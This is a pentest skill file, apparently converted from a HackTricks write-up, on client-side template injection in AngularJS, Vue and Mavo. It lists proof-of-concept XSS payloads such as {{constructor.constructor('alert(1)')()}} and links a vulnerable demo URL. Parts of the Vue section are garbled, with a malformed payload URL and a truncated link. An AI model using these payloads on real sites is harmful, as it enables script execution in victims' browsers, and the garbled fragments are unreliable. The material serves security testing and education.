---
id: challenge-client-side-template-injection-csti-a2a59b
name: Client Side Template Injection (CSTI)
description: It is like a Server Side Template Injection but in the client. The SSTI can allow you to execute code on the remote server, the CSTI could allow you to execute arbitrary JavaScript code in the victim's browser. Testing for this vulnerability is very similar as in the case of SSTI, the interpreter expects a template and will execute it. For example, with a payload like {{ 7-7 }}, if the app is vulnerable you will see a 0, and if not, you will see the original: {{ 7-7 }}
category: web
triggers: [client side template injection csti, xss, unknown, client, side, template, injection, csti]
tools: [burpsuite]
artifacts: []
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: shishirsub10-hacktricks-49adf9ae5471
source_type: challenge
version: 1.0.0
level: advanced
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Client Side Template Injection (CSTI)

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `shishirsub10-hacktricks-49adf9ae5471.json` (`TECH-21D0260226B1D373`)
**Source validation:** `imported`

## When to use

- Client Side Template Injection (CSTI)
- xss
- Unknown

## Steps

### 1. AngularJS

AngularJS is a widely-used JavaScript framework that interacts with HTML through attributes known as directives, a notable one being ng-app. This directive allows AngularJS to process the HTML content, enabling the execution of JavaScript expressions inside double curly braces. In scenarios where user input is dynamically inserted into the HTML body tagged with ng-app, it's possible to execute arbitrary JavaScript code. This can be achieved by leveraging the syntax of AngularJS within the input.

**Expected:** {{$on.constructor('alert(1)')()}} {{constructor.constructor('alert(1)')()}}

### 2. VueJS

You can find a vulnerable Vue implementation in https://vue-client-side-template-injection-example.azu.now.sh/\ Working payload: https://vue-client-side-template-injection-example.azu.now.sh/?name=%7B%7Bthis.constructor.constructor(%27alert(%22foo%22)%27)()%7D%%27\)\(\)%7D%7D) And the source code of the vulnerable example here: https://github.com/azu/vue-client-side-template-injection-example A really good post on CSTI in VUE can be found in https://portswigger.net/research/evading-defences-usin Documented artifact: "> aaa

### 3. **V3**

Credit: Gareth Heyes, Lewis Ardern & PwnFunction

**Expected:** {{_openBlock.constructor('alert(1)')()}}

### 4. **V2**

Credit: Mario Heiderich Check more VUE payloads in https://portswigger.net/web-security/cross-site-scripting/cheat-sheet#vuejs-reflected

**Expected:** {{constructor.constructor('alert(1)')()}}

### 5. Mavo

Payload: More payloads in https://portswigger.net/research/abusing-javascript-frameworks-to-bypass-xss-mitigations

**Expected:** [7*7] [(1,alert)(1)] {{top.alert(1)}} [self.alert(1)] javascript:alert(1)%252f%252f..%252fcss-images [Omglol mod 1 mod self.alert (1) andlol] [''=''or self.alert(lol)] test lolxself.alert('lol')lolx test [self.alert(1)mod1]

_No executable command or code block was present in the source._

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
